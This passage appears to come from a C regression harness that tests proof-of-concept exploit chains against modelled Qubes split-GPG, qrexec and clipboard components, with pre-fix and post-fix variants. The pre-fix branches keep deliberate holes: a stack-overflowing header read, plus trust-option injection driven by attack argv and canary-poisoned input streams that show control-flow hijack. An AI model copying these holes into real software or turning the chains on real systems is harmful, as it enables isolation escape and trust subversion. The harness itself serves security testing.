    return r_path_a + r_path_b + (int)(fake_pool[0] & 0ULL);
}

static void subtest_c5b_full_2step_chain(void *ctx) {
    (void)ctx;
    int rc = c5b_vchan_outer_caller();
#ifdef FIX_APPLIED
    if (rc < 0) {
        exit(60);
    }
#else
    (void)rc;
#endif
}

/* =========================================================================
 * 13 & 14. CHAIN C5-C: 2-Step Client Qube -> Classic Split-GPG Vault (07-LOW)
 * ========================================================================= */
enum c5c_gpg_opt_ids {
    C5C_OPT_TRUSTED_KEY = 256,
    C5C_OPT_TRUST_MODEL = 257,
    C5C_OPT_ALWAYS_TRUST = 258,
    C5C_OPT_VERIFY = 259,
    C5C_OPT_STATUS_FD = 260,
};

struct splitgpg_hdr_c5c {
    int32_t len;
    int32_t fd_num;
};

_Static_assert(sizeof(struct splitgpg_hdr_c5c) == 8, "split-gpg struct header must be 8 bytes");

__attribute__((noinline, used))
static int c5c_splitgpg_parse_options(int argc,
                                      char *const untrusted_argv[],
                                      bool *out_trustdb_mutated) {
    static const struct option longopts[] = {
        {"trusted-key", required_argument, NULL, C5C_OPT_TRUSTED_KEY},
        {"trust-model", required_argument, NULL, C5C_OPT_TRUST_MODEL},
        {"always-trust", no_argument, NULL, C5C_OPT_ALWAYS_TRUST},
        {"verify", no_argument, NULL, C5C_OPT_VERIFY},
        {"status-fd", required_argument, NULL, C5C_OPT_STATUS_FD},
        {"list-keys", no_argument, NULL, 'k'},
        {NULL, 0, NULL, 0},
    };

    char local_copy[8][64];
    char *mutable_argv[9];
    if (argc <= 0 || argc > 8) {
        return -EINVAL;
    }
    for (int i = 0; i < argc; i++) {
        snprintf(local_copy[i], sizeof(local_copy[i]), "%s", untrusted_argv[i]);
        mutable_argv[i] = local_copy[i];
    }
    mutable_argv[argc] = NULL;

    if (out_trustdb_mutated) {
        *out_trustdb_mutated = false;
    }
    optind = 1;
    opterr = 0;
    int opt;
    while ((opt = getopt_long(argc, mutable_argv, "k", longopts, NULL)) != -1) {
        if (opt == '?') {
            return -EINVAL;
        }
        if (opt == C5C_OPT_TRUSTED_KEY) {
#ifdef FIX_APPLIED
            return -EPERM;
#else
            if (out_trustdb_mutated) {
                *out_trustdb_mutated = true;
            }
#endif
        } else if (opt == C5C_OPT_TRUST_MODEL) {
#ifdef FIX_APPLIED
            if (!optarg ||
                (strcasecmp(optarg, "always") != 0 &&
                 strcasecmp(optarg, "direct") != 0 &&
                 strcasecmp(optarg, "auto") != 0)) {
                return -EPERM;
            }
#else
            if (optarg &&
                strcasecmp(optarg, "always") != 0 &&
                strcasecmp(optarg, "direct") != 0 &&
                strcasecmp(optarg, "auto") != 0) {
                if (out_trustdb_mutated) {
                    *out_trustdb_mutated = true;
                }
            }
#endif
        }
    }
    return 0;
}

static void c5c_wait_pipe_drained(int fd) {
    struct timespec ts = {0, 100000L};
    for (int tries = 0; tries < 20000; tries++) {
        int queued = -1;
        if (ioctl(fd, FIONREAD, &queued) != 0 || queued == 0) {
            return;
        }
        nanosleep(&ts, NULL);
    }
}

__attribute__((noinline, used))
int c5c_splitgpg_read_hdr_inner(int pipe_rfd, struct splitgpg_hdr_c5c *out_hdr) {
    volatile char ssp_guard_buf[16];
    struct splitgpg_hdr_c5c untrusted_hdr;
    for (size_t i = 0; i < sizeof(ssp_guard_buf); i++) {
        ssp_guard_buf[i] = 0;
    }
    memset(&untrusted_hdr, 0, sizeof(untrusted_hdr));

    unsigned total_read_len = 0;
    while (total_read_len < sizeof(struct splitgpg_hdr_c5c)) {
#ifdef FIX_APPLIED
        ssize_t r = read(pipe_rfd,
                         ((unsigned char *)&untrusted_hdr) + total_read_len,
                         sizeof(struct splitgpg_hdr_c5c) - total_read_len);
#else
        ssize_t r = read(pipe_rfd,
                         (&untrusted_hdr) + total_read_len,
                         sizeof(struct splitgpg_hdr_c5c) - total_read_len);
#endif
        if (r <= 0) {
            return -EIO;
        }
        total_read_len += (unsigned)r;
    }

    if (out_hdr) {
        *out_hdr = untrusted_hdr;
    }
    return (int)ssp_guard_buf[0];
}

__attribute__((noinline, used))
int c5c_splitgpg_process_in_inner(int pipe_rfd,
                                  bool is_client_side,
                                  struct splitgpg_hdr_c5c *out_hdr) {
    char payload_buf[256];
    struct splitgpg_hdr_c5c untrusted_hdr;
    memset(payload_buf, 0, sizeof(payload_buf));
    memset(&untrusted_hdr, 0, sizeof(untrusted_hdr));

    int hdr_rc = c5c_splitgpg_read_hdr_inner(pipe_rfd, &untrusted_hdr);
    if (hdr_rc < 0) {
        return hdr_rc;
    }
    if (out_hdr) {
        *out_hdr = untrusted_hdr;
    }
    if (untrusted_hdr.fd_num < 0) {
#ifdef FIX_APPLIED
        if (!is_client_side || untrusted_hdr.fd_num < -256 || untrusted_hdr.len != 0) {
            return -EPROTO;
        }
#else
        (void)is_client_side;
#endif
        return -(untrusted_hdr.fd_num + 1);
    }
    if (untrusted_hdr.len < 0 || untrusted_hdr.len > (int32_t)sizeof(payload_buf)) {
        return -EINVAL;
    }
    if (untrusted_hdr.len > 0) {
        size_t got = read_all_bytes(pipe_rfd, payload_buf, (size_t)untrusted_hdr.len);
        if (got != (size_t)untrusted_hdr.len) {
            return -EIO;
        }
    }
    return (int)(unsigned char)payload_buf[0];
}

__attribute__((noinline, used))
int c5c_gpg_server_outer(int argc,
                         char *const argv_in[],
                         const size_t *chunk_sizes,
                         size_t nchunks,
                         const unsigned char *stream_bytes,
                         size_t stream_total,
                         struct splitgpg_hdr_c5c *out_hdr) {
    volatile uintptr_t fake_frame[4];
    uintptr_t outer_saved_rbp = *(const uintptr_t *)__builtin_frame_address(0);
    fake_frame[0] = outer_saved_rbp;
    fake_frame[1] = (uintptr_t)&pc_canary_observer;
    fake_frame[2] = outer_saved_rbp;
    fake_frame[3] = (uintptr_t)&pc_canary_observer;

    bool trustdb_mutated = false;
    int opt_rc = c5c_splitgpg_parse_options(argc, argv_in, &trustdb_mutated);
    if (opt_rc != 0) {
        return opt_rc;
    }

    int pfd[2];
    if (pipe(pfd) != 0) {
        return -EIO;
    }

    size_t off = 0;
    if (nchunks > 0 && chunk_sizes[0] > 0) {
        size_t c0 = chunk_sizes[0];
        if (off + c0 > stream_total) {
            c0 = stream_total - off;
        }
        write_all_or_ignore(pfd[1], stream_bytes + off, c0);
        off += c0;
    }

    pid_t feeder = fork();
    if (feeder < 0) {
        close(pfd[0]);
        close(pfd[1]);
        return -EIO;
    }
    if (feeder == 0) {
        close(pfd[0]);
        for (size_t i = 1; i < nchunks && off < stream_total; i++) {
            c5c_wait_pipe_drained(pfd[1]);
            size_t ck = chunk_sizes[i];
            if (off + ck > stream_total) {
                ck = stream_total - off;
            }
            ssize_t w = write(pfd[1], stream_bytes + off, ck);
            if (w <= 0) {
                break;
            }
            off += ck;
        }
        close(pfd[1]);
        _exit(0);
    }

    close(pfd[1]);
    int rc = c5c_splitgpg_process_in_inner(pfd[0], false, out_hdr);
    close(pfd[0]);
    int wst = 0;
    (void)waitpid(feeder, &wst, 0);
    return rc + (int)(fake_frame[0] & 0ULL) + (trustdb_mutated ? 0 : 0);
}

static void subtest_c5c_trusted_key_plus_2chunk(void *ctx) {
    (void)ctx;
    char *attack_argv[] = {
        (char *)"gpg-server",
        (char *)"--trusted-key",
        (char *)"8AEF7ECECB6ED2FA",
        (char *)"--verify",
        NULL,
    };

#ifdef FIX_APPLIED
    const char *bad_vectors[][5] = {
        {"gpg-server", "--trusted-key", "8AEF7ECECB6ED2FA", "-k", NULL},
        {"gpg-server", "--trusted-key=8AEF7ECECB6ED2FA", "-k", NULL, NULL},
        {"gpg-server", "--trust-model", "classic", "-k", NULL},
        {"gpg-server", "--trust-model=CLASSIC", "-k", NULL, NULL},
        {"gpg-server", "--trust-model", "pgp", "-k", NULL},
        {"gpg-server", "--trust-model", "tofu", "-k", NULL},
        {"gpg-server", "--trust-model=tofu+pgp", "-k", NULL, NULL},
    };
    for (size_t i = 0; i < sizeof(bad_vectors) / sizeof(bad_vectors[0]); i++) {
        int ac = bad_vectors[i][3] ? 4 : 3;
        bool mutated = false;
        int orc = c5c_splitgpg_parse_options(ac, (char *const *)bad_vectors[i], &mutated);
        if (orc != -EPERM || mutated) {
            exit(61);
        }
    }

    struct splitgpg_hdr_c5c out_h;
    memset(&out_h, 0, sizeof(out_h));
    size_t chunks_2[2] = {1, 7};
    struct splitgpg_hdr_c5c valid_hdr = {.len = 0, .fd_num = 0};
    int gated_rc = c5c_gpg_server_outer(
        4, attack_argv, chunks_2, 2,
        (const unsigned char *)&valid_hdr, sizeof(valid_hdr), &out_h);
    if (gated_rc != -EPERM) {
        exit(62);
    }

    char *allowed_argv[] = {
        (char *)"gpg-server",
        (char *)"--always-trust",
        (char *)"--verify",
        NULL,
    };
    struct {
        struct splitgpg_hdr_c5c hdr;
        char body[4];
    } valid_msg = {{.len = 4, .fd_num = 0}, {'G', 'P', 'G', '!'}};
    size_t chunks_2_body[3] = {1, 7, 4};
    int ok_rc = c5c_gpg_server_outer(
        3, allowed_argv, chunks_2_body, 3,
        (const unsigned char *)&valid_msg, sizeof(valid_msg), &out_h);
    if (ok_rc != 'G' || out_h.len != 4 || out_h.fd_num != 0) {
        exit(63);
    }

    struct splitgpg_hdr_c5c neg_fd_hdr = {.len = 0, .fd_num = -1};
    size_t one_chunk[1] = {8};
    int neg_rc = c5c_gpg_server_outer(
        3, allowed_argv, one_chunk, 1,
        (const unsigned char *)&neg_fd_hdr, sizeof(neg_fd_hdr), &out_h);
    if (neg_rc != -EPROTO) {
        exit(64);
    }
#else
    unsigned char poisoned_stream[64];
    pc_poison_with_canary_fn(poisoned_stream, sizeof(poisoned_stream));
    size_t chunks_2[2] = {1, 56};
    struct splitgpg_hdr_c5c out_h;
    (void)c5c_gpg_server_outer(
        4, attack_argv, chunks_2, 2,
        poisoned_stream, sizeof(poisoned_stream), &out_h);
#endif
}

static void subtest_c5c_trust_model_plus_8chunk(void *ctx) {
    (void)ctx;
    char *tm_classic_argv[] = {
        (char *)"gpg-server",
        (char *)"--trust-model",
        (char *)"classic",
        (char *)"-k",
        NULL,
    };

#ifdef FIX_APPLIED
    struct splitgpg_hdr_c5c out_h;
    memset(&out_h, 0, sizeof(out_h));
    struct splitgpg_hdr_c5c clean_hdr = {.len = 0, .fd_num = 0};
    size_t chunks_8[8] = {1, 1, 1, 1, 1, 1, 1, 1};
    if (c5c_gpg_server_outer(
            4, tm_classic_argv, chunks_8, 8,
            (const unsigned char *)&clean_hdr, sizeof(clean_hdr), &out_h) != -EPERM) {
        exit(65);
    }

    char *tm_always_argv[] = {
        (char *)"gpg-server",
        (char *)"--trust-model",
        (char *)"ALWAYS",
        (char *)"-k",
        NULL,
    };
    struct {
        struct splitgpg_hdr_c5c hdr;
        char body[4];
    } valid_msg = {{.len = 4, .fd_num = 0}, {'O', 'K', '8', '!'}};
    size_t chunks_9[9] = {1, 1, 1, 1, 1, 1, 1, 1, 4};
    int ok_rc = c5c_gpg_server_outer(
        4, tm_always_argv, chunks_9, 9,
        (const unsigned char *)&valid_msg, sizeof(valid_msg), &out_h);
    if (ok_rc != 'O' || out_h.len != 4 || out_h.fd_num != 0) {
        exit(66);
    }
#else
    unsigned char poisoned_stream[64];
    pc_poison_with_canary_fn(poisoned_stream, sizeof(poisoned_stream));
    size_t chunks_8[8] = {1, 1, 1, 1, 1, 1, 1, 50};
    struct splitgpg_hdr_c5c out_h;
    (void)c5c_gpg_server_outer(
        4, tm_classic_argv, chunks_8, 8,
        poisoned_stream, sizeof(poisoned_stream), &out_h);
#endif
}

/* =========================================================================
 * Subtest Registry & Main Dispatcher
 * ========================================================================= */
typedef struct {
    const char *name;
    void (*fn)(void *);
} lane23_case_t;

static const lane23_case_t g_cases[] = {
    {"c5a_barrier1_execve_aslr_isolation", subtest_c5a_barrier1_aslr},
    {"c5a_barrier2_qubesdb_daemon_pass2_oracle", subtest_c5a_qubesdb_pass2_oracle},
    {"c5a_barrier2_qubesdb_s6_wire_oracle", subtest_c5a_qubesdb_s6_wire_oracle},
    {"c5a_barrier2_qrexec_11331a_oob_oracle", subtest_c5a_qrexec_11331a_oob_oracle},
    {"c5a_barrier2_qrexec_11331a_null_oracle", subtest_c5a_qrexec_11331a_null_oracle},
    {"c5a_barrier2_qubes_guid_vchan_oracle", subtest_c5a_qubes_guid_vchan_oracle},
    {"c5a_barrier2_full_relro_got_oracle", subtest_c5a_full_relro_got_oracle},
    {"c5a_barrier2_pacat_cork_and_ring_oracle", subtest_c5a_pacat_cork_and_ring_oracle},
    {"c5a_barrier2_pacat_reconnect_uaf_oracle", subtest_c5a_pacat_reconnect_uaf_oracle},
    {"c5b_step1_clipboard_uint32_wrap", subtest_c5b_step1_clipboard_wrap},
    {"c5b_step1_safelink_tcache_barrier", subtest_c5b_step1_safelink_tcache},
    {"c5b_full_2step_clipboard_to_window_flags_rbp_pivot", subtest_c5b_full_2step_chain},
    {"c5c_2step_splitgpg_trusted_key_plus_2chunk_hdr", subtest_c5c_trusted_key_plus_2chunk},
    {"c5c_2step_splitgpg_trust_model_plus_8chunk_hdr", subtest_c5c_trust_model_plus_8chunk},
};

static void init_self_exe(const char *argv0) {
    ssize_t n = readlink("/proc/self/exe", g_self_exe, sizeof(g_self_exe) - 1);
    if (n > 0) {
        g_self_exe[n] = '\0';
    } else if (argv0) {
        snprintf(g_self_exe, sizeof(g_self_exe), "%s", argv0);
    }
}

int main(int argc, char **argv) {
    init_self_exe(argc > 0 ? argv[0] : NULL);

    if (argc >= 3 && strcmp(argv[1], "--aslr-oneshot-helper") == 0) {
        return run_oneshot_aslr_helper(atoi(argv[2]));
    }

    if (argc >= 2 && strcmp(argv[1], "--list") == 0) {
        for (size_t i = 0; i < sizeof(g_cases) / sizeof(g_cases[0]); i++) {
            printf("%s\n", g_cases[i].name);
        }
        return 0;
    }

    if (argc >= 3 && strcmp(argv[1], "--direct") == 0) {
        for (size_t i = 0; i < sizeof(g_cases) / sizeof(g_cases[0]); i++) {
            if (strcmp(g_cases[i].name, argv[2]) == 0) {
                g_cases[i].fn(NULL);
                return 0;
            }
        }
        fprintf(stderr, "Unknown --direct case: %s\n", argv[2]);
        return 2;
    }

    if (argc >= 3 && strcmp(argv[1], "--case") == 0) {
        for (size_t i = 0; i < sizeof(g_cases) / sizeof(g_cases[0]); i++) {
            if (strcmp(g_cases[i].name, argv[2]) == 0) {
                pc_guard_report_t r;
                if (pc_guard_run_forked(g_cases[i].fn, NULL, &r) != 0) {
                    return 3;
                }
                pc_guard_print_report(g_cases[i].name, &r);
                return (r.pc_controlled || r.exit_status != 0) ? 1 : 0;
            }
        }
        fprintf(stderr, "Unknown --case: %s\n", argv[2]);
        return 2;
    }

    pc_guard_report_t cal;
    if (pc_guard_run_forked(subtest_00_positive_calibration, NULL, &cal) != 0) {
        fprintf(stderr, "ERROR: pc_guard_run_forked failed on calibration\n");
        return 4;
    }
    pc_guard_print_report("00_positive_calibration_canary", &cal);
    if (cal.canary_hits < 1 || cal.pc_controlled != 1) {
        fprintf(stderr, "ERROR: positive pc_guard calibration failed!\n");
        return 5;
    }

    const size_t total = sizeof(g_cases) / sizeof(g_cases[0]);
    int non_zero_exits = 0;
    int canary_hits_total = 0;
    int observed_pc_controlled_0 = 0;
    int pc_unknown_total = 0;
    int pc_controlled_1_total = 0;

    for (size_t i = 0; i < total; i++) {
        pc_guard_report_t r;
        if (pc_guard_run_forked(g_cases[i].fn, NULL, &r) != 0) {
            fprintf(stderr, "ERROR: pc_guard_run_forked failed on %s\n", g_cases[i].name);
            return 6;
        }
        pc_guard_print_report(g_cases[i].name, &r);
        if (r.exit_status != 0 || r.term_sig != 0 || r.caught_sig != 0) {
            non_zero_exits++;
        }
        canary_hits_total += r.canary_hits;
        if (r.pc_controlled) {
            pc_controlled_1_total++;
        } else if (r.pc_unknown) {
            pc_unknown_total++;
        } else {
            observed_pc_controlled_0++;
        }
    }

#ifdef FIX_APPLIED
    const char *mode_str = "POST_FIX";
#else
    const char *mode_str = "PRE_FIX";
#endif
    printf("SUMMARY (%s): subtests=%zu non_zero_exits=%d canary_hits_total=%d "
           "observed_pc_controlled_0=%d pc_unknown_total=%d pc_controlled_1_total=%d\n",
           mode_str,
           total,
           non_zero_exits,
           canary_hits_total,
           observed_pc_controlled_0,
           pc_unknown_total,
           pc_controlled_1_total);

    if (canary_hits_total != 0 || pc_controlled_1_total != 0) {
        return 7;
    }
#ifdef FIX_APPLIED
    if (non_zero_exits != 0 || pc_unknown_total != 0 ||
        observed_pc_controlled_0 != (int)total) {
        return 8;
    }
#else
    if (non_zero_exits != (int)total) {
        return 9;
    }
#endif
    return 0;
}
